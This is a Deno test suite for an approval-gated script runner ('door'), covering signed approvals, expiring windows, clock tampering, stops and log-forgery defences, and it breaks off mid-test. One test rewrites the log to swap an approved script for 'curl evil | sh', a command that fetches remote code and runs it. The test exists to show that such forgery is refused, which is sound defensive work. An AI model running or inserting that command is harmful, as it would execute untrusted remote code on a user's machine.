// The door's promises: it runs exactly the approved script, at most once, only on the word of a device that is in
// now, in records rooted in this computer's own key; it signs what it did, and that it would not; and nothing the
// box daemon writes, drops or brings back can change any of that.
import { assert, assertEquals, assertRejects } from "./assert.ts";
import { b64, hex, random, unb64, utf8 } from "../src/core/bytes.ts";
import { signGrant } from "../src/core/door_auth.ts";
import { encodeLetNote } from "../src/core/note.ts";
import { ownerIntent } from "../src/core/owner_enrollment.ts";
import { seal, sealHash } from "../src/core/seal.ts";
import { doorClient, serveDoor } from "../src/door/socket.ts";
import { type DoorChallenge, encodeSignedGrant, grantArgs, letRequest, stopText } from "../src/core/wire.ts";
import { generate, importSecret, publicBytes, type Secret, sign } from "../src/core/keys.ts";
import { type Body, makeEntry, parseEntry, signRunning, spell, statement, verifyCheckpoint } from "../src/core/log.ts";
import { clock, Door, lastMark, MAX_RUNNING, type Signed } from "../src/exec/door.ts";
import { Journal, readJournal } from "../src/box/journal.ts";
import { doorKey, doorWorld as world, rewrite, said } from "./doorworld.ts";
import { lead, newBox, you } from "./world.ts";

const sleep = (ms: number) => new Promise((r) => setTimeout(r, ms));
/** The door's permissions as demo/box.sh and deploy/io-door.service give them (its own folder is `dir`). */
const shipped = (dir: string) => ["run", "--quiet", "--allow-read", `--allow-write=${dir}`, "--allow-run", "--allow-env", "--allow-sys=osUptime,uid"];
const STALE = "no longer good", CLOSED = "The window it was asked under has closed.";
const body = (s: Signed) => JSON.parse(s.text) as Body & { request: string; why?: string; grant?: string; over?: true };

Deno.test("door: runs an approved script once; it signs that it starts, with its own clock and what it knew, and then what happened", async () => {
  const w = await world();
  const req = await w.ask("echo hello from the host; echo and stderr >&2");
  await w.decide(req.hash, true);
  const t0 = Date.now(), { started, result } = await w.run(req.hash), s = body(started), r = said(result);
  assert(s.type === "start" && s.at >= t0 && s.at <= Date.now() && s.head === w.roster.head);
  assertEquals([r.outcome, r.exit, r.output, r.request], ["ran", 0, "hello from the host\nand stderr\n", req.hash]);
  assert(r.at >= s.at);
  await assertRejects(() => w.door.run(req.hash), "already run");
  // the chat takes the door's words as they are, and nothing else for them
  await w.record(started);
  await w.record(result);
  assertEquals(w.chat.requests.get(req.hash)?.result?.output, r.output);
  const other = await w.ask("true");
  await assertRejects(() => w.put("chat", { kind: "box" }, result.text.replace(req.hash, other.hash), result.sig), "the door's to sign");
});

Deno.test("door: nothing begins under a clock that reads before 1970, and what the door signs is never dated before it: a script that was running when the clock was set back still gets a result the chat takes", async () => {
  const w = await world();
  const req = await w.ask("sleep 0.4; echo done"), other = await w.ask("true");
  await w.decide(req.hash, true);
  await w.decide(other.hash, true);
  // the script has begun (the door has said so) when the clock is set back to long before 1970
  let off = () => {};
  const begun = new Promise<void>((ok) => off = w.door.follow((s) => body(s).type === "start" && ok()));
  const going = w.run(req.hash);
  await begun;
  off();
  const { started, result } = await meanwhile({ now: -(Date.now() + 365 * 24 * 60 * minutes) }, async () => {
    assert(clock.now() < 0);
    await assertRejects(() => w.door.run(other.hash), "before 1970");
    return await going;
  });
  const first = body(started);
  assert(first.type === "start" && first.at > 0);
  assertEquals([said(result).outcome, said(result).output, said(result).at], ["ran", "done\n", 0]);
  // the chat takes both as they are: the request has its result, and is not left open for good
  await w.record(started);
  await w.record(result);
  assertEquals(w.chat.requests.get(req.hash)?.result?.output, "done\n");
  // ...and with the clock right again the other request runs as ever
  assertEquals(said((await w.run(other.hash)).result).outcome, "ran");
});

Deno.test("door: refuses what was not approved, or refused", async () => {
  const w = await world();
  const a = await w.ask("true"), b = await w.ask("true");
  await assertRejects(() => w.door.run(a.hash), "not approved");
  await w.decide(b.hash, false);
  await assertRejects(() => w.door.run(b.hash), "refused");
  await assertRejects(() => w.door.run("no-such-hash"), "no such request");
});

Deno.test("door: an approval from a device removed afterwards is void, and the door says so in its own signed words, for good", async () => {
  const w = await world();
  const req = await w.ask("true");
  await w.decide(req.hash, true);
  await w.state(w.box.root, { type: "device.remove", id: w.laptop.id });
  const begun = await w.door.run(req.hash);
  assert("declined" in begun);
  assert(body(begun.declined).type === "declined" && body(begun.declined).why!.includes("since been removed"));
  // that request is over: asked again, nothing runs; and the same signed words are given until the chat holds them
  await assertRejects(() => w.door.run(req.hash), "over");
  assertEquals((await w.door.backlog()).signed, [begun.declined]);
  await w.record(begun.declined);
  assertEquals(w.chat.requests.get(req.hash)?.declined, body(begun.declined).why);
  assertEquals((await w.door.backlog()).signed, []);
});

Deno.test("door: records rooted in another computer's key are refused, and the door stops", async () => {
  const w = await world();
  const req = await w.ask("true");
  await w.decide(req.hash, true);
  const stranger = await newBox(), stopped: Error[] = [];
  const door = await Door.open({ logs: w.dir, own: `${w.dir}/door2`, boxId: w.box.id, root: stranger.root.pub, key: stranger.root, broken: (e) => stopped.push(e) });
  await assertRejects(() => door.run(req.hash), "not rooted in this computer's own key");
  await assertRejects(() => door.run(req.hash), "not rooted"); // and it stays refused
  assertEquals(stopped.length, 1); // its owner is told, once: it ends the process, and a new door reads from the start
});

Deno.test("door: a daemon that rewrites the requested script cannot get it run", async () => {
  const w = await world();
  const req = await w.ask("echo harmless");
  await w.decide(req.hash, true);
  w.close();
  // the daemon rewrites its own chat log: a different script in the same place, the chain recomputed
  let forged = "";
  await rewrite(`${w.dir}/chat.log`, async (records) => {
    const [seq, prev, at, by, text, , salt] = JSON.parse(records[0]);
    const row = JSON.stringify([seq, prev, at, by, text.replace("echo harmless", "curl evil | sh"), null, salt]);
    forged = (await parseEntry(row)).hash;
    return [row];
  });
  // the signed decision names the original request's hash, which no longer exists
  const door = await w.open("door-fresh");
  await assertRejects(() => door.run(req.hash), "no such request");
  await assertRejects(() => door.run(forged), "not approved");
});

Deno.test("door: a script that outlives its deadline is stopped, and one the person stops ends at once", async () => {
  const w = await world();
  const slow = await w.ask("sleep 5", { timeout: 1 });
  await w.decide(slow.hash, true);
  const r = said((await w.run(slow.hash)).result);
  assertEquals(r.outcome, "timeout");
  assert((r.ms ?? 0) < 3000);
  const long = await w.ask("echo going; sleep 30");
  await w.decide(long.hash, true);
  const running = w.run(long.hash);
  await sleep(400);
  assert(w.door.stop(long.hash));
  const stopped = said((await running).result);
  assertEquals([stopped.outcome, stopped.output], ["stopped", "going\n"]);
  assert((stopped.ms ?? 0) < 3000);
  assert(!w.door.stop(long.hash));
});

Deno.test("door: started the way it ships, it can stop what it runs", async () => {
  // the door's permissions as demo/box.sh gives them: with a list of programs in place of the plain permission to
  // run, the runtime refuses to signal a script's process group and a deadline does nothing
  // (one place says what the door is given: the runbook, which the service unit starts in the foreground)
  const line = (await Deno.readTextFile(new URL("../demo/box.sh", import.meta.url))).split("\n").filter((l) => l.includes("--allow-run")).join(" ");
  assert(/--allow-run(\s|$)/.test(line), "demo/box.sh: the door needs --allow-run without a list");
  // and it asks who it runs as, and how long the computer has been up: that is the clock a yes lives by
  assert(line.includes("--allow-sys=osUptime,uid") && line.includes("--allow-env"), "demo/box.sh: the door's permissions are not the ones this test runs it with");
  assert((await Deno.readTextFile(new URL("../deploy/io-door.service", import.meta.url))).includes("demo/box.sh door "));
  const fixture = new URL("./fixtures/door_deadline.ts", import.meta.url).pathname;
  const dir = await Deno.makeTempDir();
  const out = await new Deno.Command(Deno.execPath(), {
    args: [...shipped(dir), fixture, dir],
    stdout: "piped",
    stderr: "piped",
  }).output();
  const said = new TextDecoder().decode(out.stdout).trim();
  assert(said.startsWith("timeout "), `${said} ${new TextDecoder().decode(out.stderr)}`);
  assert(Number(said.split(" ")[1]) < 3000, said);
});

Deno.test("door: two simultaneous calls for one approved request run it once; and only so many scripts run at once", async () => {
  const w = await world();
  const req = await w.ask("echo once");
  await w.decide(req.hash, true);
  const both = await Promise.allSettled([w.door.run(req.hash), w.door.run(req.hash), w.door.run(req.hash)]);
  assertEquals(both.filter((r) => r.status === "fulfilled").length, 1);
  // one more than the door takes is not run, and not refused for good: it is told to wait, and runs when there is room
  const many = [];
  for (let i = 0; i <= MAX_RUNNING; i++) many.push(await w.ask("sleep 20"));
  for (const r of many) await w.decide(r.hash, true);
  for (const r of many.slice(0, MAX_RUNNING)) assert("started" in await w.door.run(r.hash));
  const last = many[MAX_RUNNING].hash;
  await assertRejects(() => w.door.run(last), "has to wait");
  // while all of that runs, a stop is answered at once, and so is the door's word on how far it has read
  assert(w.door.stop(many[0].hash));
  assert((await w.door.checkpoint()).box.seq === w.roster.seq);
  for (let i = 0; i < 50 && !("started" in await w.door.run(last).catch(() => ({}))); i++) await sleep(100);
  await w.door.shutdown();
  // told to stop, the door ends what runs, records it, and takes nothing new
  const ended = (await w.door.backlog()).signed.map(said).filter((r) => r.outcome === "stopped").length;
  assertEquals(ended, MAX_RUNNING + 1);
  const late = await w.ask("true");
  await w.decide(late.hash, true);
  await assertRejects(() => w.door.run(late.hash), "being stopped");
});

Deno.test("door: what it did is never lost: a result nobody recorded is given again, a script cut short is closed, and what runs now has its start", async () => {
  const w = await world();
  const a = await w.ask("echo a"), b = await w.ask("echo b"), c = await w.ask("sleep 30"), d = await w.ask("echo d; sleep 30");
  for (const r of [a, b, c, d]) await w.decide(r.hash, true);
  const [ra] = await Promise.all([w.run(a.hash), w.run(b.hash)]);
  await w.record(ra.result); // the daemon recorded one, and stopped before the other
  await w.door.run(c.hash); // and the door itself is ended under a third: no end of it on record
  await sleep(300);
  w.door.stop(c.hash);
  await sleep(300);
  await Deno.remove(`${w.dir}/door/outbox/${c.hash}.json`).catch(() => {});
  w.door.close();
  await rewrite(`${w.dir}/door/door.log`, (records) => records.filter((r) => !(r.includes('"k":"end"') && r.includes(c.hash))));
  // a kept result that is not whole (a power cut) is as good as none: the outcome is still on record
  await Deno.writeTextFile(`${w.dir}/door/outbox/${b.hash}.json`, "");
  const again = await w.open();
  const open = (await again.backlog()).signed.map(said).sort((x, y) => x.request < y.request ? -1 : 1);
  const want = [{ request: b.hash, outcome: "ran", output: undefined, lost: true }, { request: c.hash, outcome: "interrupted", output: undefined, lost: undefined }]
    .sort((x, y) => x.request < y.request ? -1 : 1);
  assertEquals(open.map((r) => ({ request: r.request, outcome: r.outcome as string, output: r.output, lost: r.lost as boolean | undefined })), want);
  await assertRejects(() => again.run(c.hash), "already run"); // never a second time
  // asked again, the same signed words; a script that runs now is in it with its start; once the chat holds them, none
  const begun = await again.run(d.hash);
  assert("started" in begun);
  const twice = await again.backlog();
  assertEquals([twice.signed.length, twice.running, twice.signed.find((s) => body(s).type === "start")?.text], [3, 1, begun.started.text]);
  assertEquals(twice.signed.filter((s) => body(s).type === "result").map((s) => s.text).sort(), (await again.backlog()).signed.filter((s) => body(s).type === "result").map((s) => s.text).sort());
  for (const s of twice.signed) await w.record(s);
  assertEquals((await again.backlog()).signed, []);
  assertEquals([...Deno.readDirSync(`${w.dir}/door/outbox`)].length, 0);
  again.stop(d.hash);
  await again.shutdown();
});

Deno.test("door: a daemon that takes back a removal, the end of a window, or a result the chat held, is refused from then on", async () => {
  const w = await world();
  const req = await w.ask("echo revived");
  await w.decide(req.hash, true);
  await w.state(w.box.root, { type: "device.remove", id: w.laptop.id });
  assert("declined" in await w.door.run(req.hash)); // the door saw the removal
  w.close();
  // within a run, what the door has read cannot be taken back at all
  await rewrite(`${w.dir}/box.log`, (records) => records.slice(0, -1));
  await assertRejects(() => w.door.review(), "shorter than what was already read");
  // and a door started again remembers how far it had come
  w.door.close();
  const again = await w.open();
  await assertRejects(() => again.review(), "no longer contains");
  // the same for "End now": the window's end is in the box log, and the door has seen it
  const v = await world();
  const first = await v.ask("true");
  await v.grant(first.hash, "you", 60);
  await v.state(v.laptop, { type: "revoke", request: first.hash });
  await v.door.review();
  await v.ask("echo back");
  v.close();
  await rewrite(`${v.dir}/box.log`, (records) => records.slice(0, -1));
  await assertRejects(() => v.open(), "in use by another Io process"); // two doors on one box is a mistake, and says so
  v.door.close();
  await assertRejects(async () => (await v.open()).review(), "no longer contains");
  // and for the conversation: once the door has let go of a result because the chat held it, a chat cut back to
  // before it is not the chat any more (the door does not sign for that script a second time)
  const u = await world();
  const ran = await u.ask("echo once");
  await u.decide(ran.hash, true);
  await u.record((await u.run(ran.hash)).result);
  await u.door.review();
  u.close();
  u.door.close();
  await rewrite(`${u.dir}/chat.log`, (records) => records.slice(0, -1));
  await assertRejects(async () => (await u.open()).backlog(), "no longer contains");
});

Deno.test("door: a script is over when its shell is; what it left running goes on, also when it prints, and the result says so", async () => {
  const w = await world();
  // something left in the background keeps the output open (a server started by a script does): the door does not
  // wait for it, does not call the script late, and does not end what the script meant to leave by closing its output
  const marker = `${w.dir}/left-running`;
  const req = await w.ask(`(sleep 1; echo "server: listening"; touch ${marker}) & echo started`, { timeout: 30 });
  await w.decide(req.hash, true);
  const t0 = Date.now();
  const r = said((await w.run(req.hash)).result);
  assert(Date.now() - t0 < 900, `the door waited ${Date.now() - t0} ms`);
  assertEquals([r.outcome, r.exit, r.output, r.left], ["ran", 0, "started\n", true]);
  await sleep(1300);
  assert(await Deno.stat(marker).then(() => true, () => false), "what the script left running was ended");
  // a stop that comes just after the shell has ended ends nothing: the script was over
  const quick = await w.ask(`(sleep 0.6; touch ${marker}2) & echo done`);
  await w.decide(quick.hash, true);
  const running = w.run(quick.hash);
  await sleep(150);
  w.door.stop(quick.hash);
  assertEquals(said((await running).result).outcome, "ran");
  await sleep(800);
  assert(await Deno.stat(`${marker}2`).then(() => true, () => false));
  // a script that is itself still going at its deadline is stopped, with everything it started
  const slow = await w.ask(`sleep 6 & (sleep 2; touch ${marker}3) & sleep 6`, { timeout: 1 });
  await w.decide(slow.hash, true);
  assertEquals(said((await w.run(slow.hash)).result).outcome, "timeout");
  await sleep(1500);
  assert(!await Deno.stat(`${marker}3`).then(() => true, () => false), "something outlived the deadline");
});

Deno.test("door: what a stop or the deadline could not reach, and still holds the script's output, the result says was left running", async () => {
  const w = await world();
  // something started in a session of its own (as setsid, a service wrapper or `ssh -f` start it) is out of the
  // script's process group: the kill does not reach it
  for (const [how, timeout] of [["stopped", 30], ["timeout", 1]] as const) {
    const pid = `${w.dir}/survivor-${how}`;
    const req = await w.ask(`setsid sh -c 'echo $$ > ${pid}; sleep 20' & echo begun; sleep 30`, { timeout });
    await w.decide(req.hash, true);
    const running = w.run(req.hash);
    await sleep(600);
    if (how === "stopped") assert(w.door.stop(req.hash));
    const r = said((await running).result);
    try {
      assertEquals([r.outcome, r.output, r.left], [how, "begun\n", true]);
    } finally {
      try {
        Deno.kill(-Number(await Deno.readTextFile(pid)), "SIGKILL");
      } catch { /* gone */ }
    }
  }
  // and what the kill did reach is not said to be left
  const ended = await w.ask("sleep 20 & echo begun; sleep 30");
  await w.decide(ended.hash, true);
  const running = w.run(ended.hash);
  await sleep(600);
  assert(w.door.stop(ended.hash));
  assertEquals(said((await running).result).left, undefined);
});

Deno.test("door: a script that prints without end keeps 64 KiB, and says how much there was beside it, not in it", async () => {
  const w = await world();
  const req = await w.ask("head -c 3000000 /dev/zero | tr '\\0' 'a'");
  await w.decide(req.hash, true);
  const { result } = await w.run(req.hash), r = said(result);
  assertEquals([r.outcome, r.output === "a".repeat(65536), r.bytes], ["ran", true, 3000000]);
  await w.record(result); // and the chat takes it
});

Deno.test("door: a script starts with the person's plain environment, not with what the door was started with", async () => {
  const w = await world();
  Deno.env.set("IO_TEST_SECRET", "a model's key");
  try {
    const req = await w.ask('echo "[$IO_TEST_SECRET] $HOME"; env | grep -c IO_TEST || true');
    await w.decide(req.hash, true);
    assertEquals(said((await w.run(req.hash)).result).output, `[] ${Deno.env.get("HOME")}\n0\n`);
  } finally {
    Deno.env.delete("IO_TEST_SECRET");
  }
});

Deno.test("door: inside an open window, scripts it covers run without a decision of their own; the door finds the window itself", async () => {
  const w = await world();
  const before = await w.ask("true");
  const first = await w.ask("echo first");
  await w.grant(first.hash, "you", 60);
  assertEquals(said((await w.run(first.hash)).result).output, "first\n");
  const next = await w.ask("echo next");
  const { started, result } = await w.run(next.hash);
  assertEquals([said(result).output, said(result).grant, body(started).grant], ["next\n", first.hash, first.hash]);
  await w.record(started), await w.record(result);
  // a script that asks for root is not covered by a window for scripts as you, nor anything asked before it opened
  const root = await w.ask("id -u", { sudo: true });
  await assertRejects(() => w.door.run(root.hash), "not approved");
  await assertRejects(() => w.door.run(before.hash), "not approved");
  await assertRejects(() => w.door.run(next.hash), "already run");
  // a request with a decision of its own goes by that, not by the window
  const own = await w.ask("true");
  await w.decide(own.hash, false);
  await assertRejects(() => w.door.run(own.hash), "refused");
  // the window goes with the device that opened it
  await w.state(w.box.root, { type: "device.remove", id: w.laptop.id });
  await assertRejects(async () => w.door.run((await w.ask("true")).hash), "not approved");
});

/** The door's clocks, moved by a test: the computer has been up `up` longer, the time of day is `now` further on; or the computer was started anew. */
async function meanwhile<T>(o: { up?: number; now?: number; boot?: string }, then: () => Promise<T>): Promise<T> {
  const was = { ...clock };
  if (o.up) clock.up = () => was.up() + o.up!;
  if (o.now) clock.now = () => was.now() + o.now!;
  if (o.boot) clock.boot = () => Promise.resolve(o.boot!);
  try {
    return await then();
  } finally {
    Object.assign(clock, was);
  }
}
const minutes = 60_000;

Deno.test("door: what was stopped before it began does not begin, and the door says so as its last word; it signs nothing about a request nobody allowed", async () => {
  const w = await world();
  const stop = (target: string) => w.put("chat", you(w.laptop), spell({ type: "stop", target }));
  // approved, then stopped in the conversation before the door was asked: it does not run, and that is its end
  const first = await w.ask("echo never");
  await w.decide(first.hash, true);
  await stop(first.hash);
  const no = await w.door.run(first.hash);
  assert("declined" in no && body(no.declined).over === true && !!body(no.declined).why?.includes("stopped before it began"));
  await w.record(no.declined);
  await assertRejects(() => w.door.run(first.hash), "over");
  // under a window, the same
  const opener = await w.ask("true");
  await w.grant(opener.hash, "you", 60);
  await w.run(opener.hash);
  const covered = await w.ask("echo nor this");
  await stop(covered.hash);
  const under = await w.door.run(covered.hash);
  assert("declined" in under && body(under.declined).over === true);
  await w.state(w.laptop, { type: "revoke", request: opener.hash });
  // a stop for a request nobody allowed: the door has nothing to say (it signs no refusal on the conversation's word alone)
  const open = await w.ask("echo undecided");
  await stop(open.hash);
  await assertRejects(() => w.door.run(open.hash), "not approved");
  // told to the door itself, a moment before the conversation holds it: the same end
  const quick = await w.ask("echo quick");
  await w.decide(quick.hash, true);
  assertEquals(w.door.stop(quick.hash), false); // (nothing of it runs yet)
  const told = await w.door.run(quick.hash);
  assert("declined" in told && body(told.declined).over === true);
  // and a stop is no way to end what runs for anyone but its own request: another approved request runs as ever
  const other = await w.ask("echo other");
  await w.decide(other.hash, true);
  assertEquals(said((await w.run(other.hash)).result).output, "other\n");
  w.door.close();
  w.close();
});

Deno.test("door: a stop it is told after it judged a request, before the script exists, is kept as well: told false, nothing of it runs, as you or as root", async () => {
  const w = await world();
  const append = Journal.prototype.append, made = (name: string) => Deno.stat(`${w.dir}/${name}`).then(() => true, () => false);
  // the stop comes as a `{stop}` line on the door's socket does (at once, outside the door's queue), while the door
  // writes a record on its way to begin the request: what it pins of what it read, or its start
  const told: boolean[] = [];
  const stopAt = (hash: string, record: string) => {
    Journal.prototype.append = function (this: Journal, r: string) {
      if (r.includes(`"k":"${record}"`) && (record === "pin" || r.includes(hash))) (Journal.prototype.append = append, told.push(w.door.stop(hash)));
      return append.call(this, r);
    };
  };
  try {
    // before its start is noted: it does not begin, and that is its end
    const one = await w.ask(`touch ${w.dir}/one`);
    await w.decide(one.hash, true);
    await w.door.review(); // (what the door pins next is the one on its way to the start)
    stopAt(one.hash, "pin");
    const no = await w.door.run(one.hash);
    assert("declined" in no && body(no.declined).over === true && !!body(no.declined).why?.includes("stopped before it began"));
    // while its start is noted: the start stands, and its result says it was stopped, with nothing it printed
    const two = await w.ask(`touch ${w.dir}/two; echo ran`);
    await w.decide(two.hash, true);
    stopAt(two.hash, "start");
    const r = said((await w.run(two.hash)).result);
    assertEquals([r.outcome, r.output], ["stopped", undefined]);
    // as root, while the door finds root's helper: the helper is not asked to begin it (only, then, what its record
    // holds of it)
    const helper = await helperProgram(w);
    const three = await w.ask(`touch ${w.dir}/three`, { sudo: true });
    await w.decide(three.hash, true);
    const door = await w.open("door-with-helper", { helper: () => (told.length < 3 && told.push(door.stop(three.hash)), Promise.resolve(helper)) });
    const root = await door.run(three.hash);
    assert("declined" in root && body(root.declined).over === true && !!body(root.declined).why?.includes("stopped before it began"), JSON.stringify(root));
    await door.shutdown();
    await sleep(300);
    assertEquals(told, [false, false, false]);
    assertEquals([await made("one"), await made("two"), await made("three")], [false, false, false]);
  } finally {
    Journal.prototype.append = append;
    await w.door.shutdown();
    w.close();
  }
});

Deno.test("door: an invited agent changes nothing about a window: what the box's own agent asks under one runs, with a guest in as without; a window opens only against the list its device saw", async () => {
  const w = await world();
  const first = await w.ask("true");
  await w.grant(first.hash, "you", 60);
  assertEquals(said((await w.run((await w.ask("echo under the window")).hash)).result).output, "under the window\n");
  // the person invites a friend's agent into the conversation: the window they opened is still their word
  const friend = await newBox();
  await w.state(w.laptop, { type: "guest.add", box: friend.id, key: friend.daemon.pub, agent: "scout", from: 0, after: w.roster.after });
  assertEquals(said((await w.run((await w.ask("echo with a guest in")).hash)).result).output, "with a guest in\n");
  // a window that comes with a yes while the guest is in is a window like any other
  await w.state(w.laptop, { type: "revoke", request: first.hash });
  await assertRejects(async () => w.door.run((await w.ask("echo after it was ended")).hash), "not approved");
  const second = await w.ask("echo second");
  await w.grant(second.hash, "you", 60);
  assertEquals(said((await w.run(second.hash)).result).output, "second\n");
  assertEquals(said((await w.run((await w.ask("echo and what is asked after")).hash)).result).output, "and what is asked after\n");
  // the guest leaves: nothing about the window changes; the person ends it as ever
  await w.state(w.laptop, { type: "guest.remove", box: friend.id, agent: "scout", after: w.roster.after });
  assertEquals(said((await w.run((await w.ask("echo still")).hash)).result).output, "still\n");
  await w.state(w.laptop, { type: "revoke", request: second.hash });
  await assertRejects(async () => w.door.run((await w.ask("echo not any more")).hash), "not approved");
  // A yes with a window that was signed against one list of who is in and reaches the log after that list has
  // moved (held back on its way, by anyone, while someone came and went): its own request runs, and the window it
  // brought is no window. One consistent history, no clock set, nothing forged.
  const seen = w.roster.after, mine = await w.ask("echo mine"), at = Date.now();
  await w.state(w.laptop, { type: "guest.add", box: friend.id, key: friend.daemon.pub, agent: "scout", from: 0, after: w.roster.after });
  const prompted = await w.ask("echo what was asked a little later");
  await w.state(w.laptop, { type: "guest.remove", box: friend.id, agent: "scout", after: w.roster.after });
  await w.state(w.laptop, { type: "decide", request: mine.hash, run: true, at, time: await w.time(at), grant: { level: "you", until: at + 3_600_000, after: mine.hash, list: seen } });
  assertEquals(said((await w.run(mine.hash)).result).output, "mine\n");
  await assertRejects(() => w.door.run(prompted.hash), "not approved");
  await assertRejects(async () => w.door.run((await w.ask("echo nor anything after")).hash), "not approved");
  w.door.close();
  w.close();
});

Deno.test("door: a window ends when it is ended, when the computer has been up for as long as it had left, and when the computer is started anew; the time of day opens nothing again", async () => {
  const w = await world();
  const first = await w.ask("true");
  await w.grant(first.hash, "you", 60);
  await w.state(w.laptop, { type: "revoke", request: first.hash });
  await assertRejects(async () => w.door.run((await w.ask("echo nope")).hash), "not approved");
  // ten minutes: the door notes when it first saw the window, and from then on counts by how long the computer is up
  const second = await w.ask("true");
  await w.grant(second.hash, "you", 10);
  const inside = await w.ask("echo inside"), late = await w.ask("echo late"), later = await w.ask("echo later");
  assertEquals(said((await w.run(inside.hash)).result).output, "inside\n");
  await meanwhile({ up: 9 * minutes, now: 3 * 60 * minutes }, async () => { // (the time of day far on: not asked again)
    assert("started" in await w.door.run((await w.ask("true")).hash));
  });
  const begun = await meanwhile({ up: 11 * minutes }, () => w.door.run(late.hash));
  assert("declined" in begun && body(begun.declined).why === CLOSED);
  // that refusal is not the request's end (it never had a yes of its own), and the same words are not signed twice;
  // nor does the time of day, set back to when the window was open, open it again
  await meanwhile({ up: 11 * minutes, now: -11 * minutes }, async () => {
    assertEquals(await w.door.run(late.hash), begun);
    assert("declined" in await w.door.run(later.hash));
  });
  await w.state(w.laptop, { type: "revoke", request: second.hash }); // (the test's clocks are back: it is ended for what follows)
  // a window dated ahead of the door's clock is no window (a device dates in the door's own time: this one did not)
  const third = await w.ask("true");
  await w.grant(third.hash, "you", 10, w.laptop, Date.now() + 5 * minutes);
  const early = await w.door.run((await w.ask("echo early")).hash);
  assert("declined" in early && body(early.declined).why === CLOSED);
  // one that reaches the door late has what was left of it then, and no more
  const fourth = await w.ask("true");
  await w.grant(fourth.hash, "you", 10, w.laptop, Date.now() - 8 * minutes);
  assert("started" in await w.door.run((await w.ask("true")).hash));
  assert("declined" in await meanwhile({ up: 3 * minutes }, async () => w.door.run((await w.ask("true")).hash)));
  await w.state(w.laptop, { type: "revoke", request: fourth.hash });
  // and no window is open after the computer was started anew, whatever the clocks say then
  const fifth = await w.ask("true");
  await w.grant(fifth.hash, "you", 60);
  const under = await w.ask("echo after the restart");
  await w.door.review();
  w.door.close();
  await meanwhile({ boot: "0f0f0f0f-aaaa-bbbb-cccc-121212121212" }, async () => {
    const again = await w.open();
    const no = await again.run(under.hash);
    assert("declined" in no && body(no.declined).why === CLOSED);
    again.close();
  });
});

Deno.test("door: an approval is for now: too old or dated ahead when the door first sees it, brought out after longer than it had left, or after the computer was started anew, it is refused for good", async () => {
  const w = await world();
  const fresh = await w.ask("echo fresh");
  await w.decide(fresh.hash, true);
  assertEquals(said((await w.run(fresh.hash)).result).output, "fresh\n");
  // signed an hour ago and held back, or dated an hour ahead to be brought out then: the door runs neither, ever
  const stale = await w.ask("echo stale"), future = await w.ask("echo from the future");
  await w.decide(stale.hash, true, w.laptop, Date.now() - 60 * minutes);
  await w.decide(future.hash, true, w.laptop, Date.now() + 60 * minutes);
  for (const r of [stale, future]) {
    const begun = await w.door.run(r.hash);
    assert("declined" in begun && body(begun.declined).why!.includes(STALE));
  }
  // the clocks meet: it was refused, and stays refused
  await meanwhile({ now: 60 * minutes, up: 60 * minutes }, () => assertRejects(() => w.door.run(future.hash), "over"));
  // seen in time, and then kept from running for longer than it had left (the daemon did not ask): refused, and the
  // time of day set back to the moment it was signed does not bring it back
  const held = await w.ask("echo held back");
  await w.decide(held.hash, true);
  await w.door.review();
  const begun = await meanwhile({ up: 16 * minutes, now: -16 * minutes }, () => w.door.run(held.hash));
  assert("declined" in begun && body(begun.declined).why!.includes(STALE));
  await assertRejects(() => w.door.run(held.hash), "over");
  // seen in time, and the computer was started anew before it ran: refused
  const before = await w.ask("echo before the restart");
  await w.decide(before.hash, true);
  await w.door.review();
  w.door.close();
  await meanwhile({ boot: "0f0f0f0f-aaaa-bbbb-cccc-121212121212" }, async () => {
    const again = await w.open(), no = await again.run(before.hash);
    assert("declined" in no && body(no.declined).why!.includes(STALE));
    again.close();
  });
});

Deno.test("door: how old a yes is stands in the yes: the door's own running time, which the daemon cannot keep from ageing and no clock that is set can move", async () => {
  const w = await world();
  // A yes the daemon keeps to itself: the door has never seen it. It ages all the same, by how long the computer has
  // been up since the door's running time it names, and the time of day set back to its moment gains nothing.
  const held = await w.ask("echo held back"), kept = await w.ask("echo kept for later"), opener = await w.ask("true");
  const signed = {
    held: await statement(w.laptop, w.box.id, { type: "decide", request: held.hash, run: true, at: Date.now(), time: await w.time() }),
    kept: await statement(w.laptop, w.box.id, { type: "decide", request: kept.hash, run: true, at: Date.now(), time: await w.time() }),
    window: await statement(w.laptop, w.box.id, {
      type: "decide",
      request: opener.hash,
      run: true,
      at: Date.now(),
      time: await w.time(),
      grant: { level: "you", until: Date.now() + 10 * minutes, after: opener.hash, list: w.roster.after },
    }),
  };
  for (const s of Object.values(signed)) await w.authorize(w.laptop, s, "decide.allow");
  const under = await w.ask("echo under a window nobody saw open");
  await meanwhile({ up: 16 * minutes, now: -16 * minutes }, async () => {
    await w.put("box", you(w.laptop), signed.held.text, signed.held.sig); // (only now does it reach the log)
    const no = await w.door.run(held.hash);
    assert("declined" in no && body(no.declined).over === true && body(no.declined).why!.includes(STALE));
    await w.put("box", you(w.laptop), signed.window.text, signed.window.sig);
    const closed = await w.door.run(under.hash);
    assert("declined" in closed && body(closed.declined).why === CLOSED, "the window ran out while it was kept back");
  });
  await w.state(w.laptop, { type: "revoke", request: opener.hash }); // (the test's clocks are back: it is ended for what follows)
  // ...and one kept until the computer was started anew is from another start of it, whatever the clock says then
  w.door.close();
  await meanwhile({ boot: "0f0f0f0f-aaaa-bbbb-cccc-121212121212", now: -5 * minutes }, async () => {
    const again = await w.open();
    await w.put("box", you(w.laptop), signed.kept.text, signed.kept.sig);
    const no = await again.run(kept.hash);
    assert("declined" in no && body(no.declined).why!.includes(STALE));
    again.close();
  });
  const door = await w.open(), run = (hash: string) => w.run(hash, door);
  // The date a device writes (`at`) is for people: with the door's running time of a moment ago, a yes dated a year
  // back or a year on runs.
  for (const [say, at] of [["dated long ago", Date.now() - 365 * 24 * 60 * minutes], ["dated far ahead", Date.now() + 365 * 24 * 60 * minutes]] as const) {
    const r = await w.ask(`echo ${say}`);
    await w.state(w.laptop, { type: "decide", request: r.hash, run: true, at, time: await w.time() });
    assertEquals(said((await run(r.hash)).result).output, `${say}\n`);
  }
  // A running time is the door's word or it is nothing: signed by another key (the daemon's, a device's own),
  // by this computer for another box, one whose number was changed, or one from a start of the computer that never
  // was: each is a yes with no time left, refused for good.
  const mark = b64(door.bootId), other = await newBox();
  const good = await w.time();
  const forged = [
    await signRunning(w.box.daemon, w.box.id, mark, clock.up()),
    await signRunning(w.laptop, w.box.id, mark, clock.up()),
    await signRunning(w.box.root, other.id, mark, clock.up()),
    { ...good, up: good.up + 1 },
    await signRunning(w.box.root, w.box.id, "A".repeat(42) + "Q", clock.up()),
    await signRunning(w.box.root, w.box.id, mark, clock.up() + 5 * minutes), // (a time that is still to come)
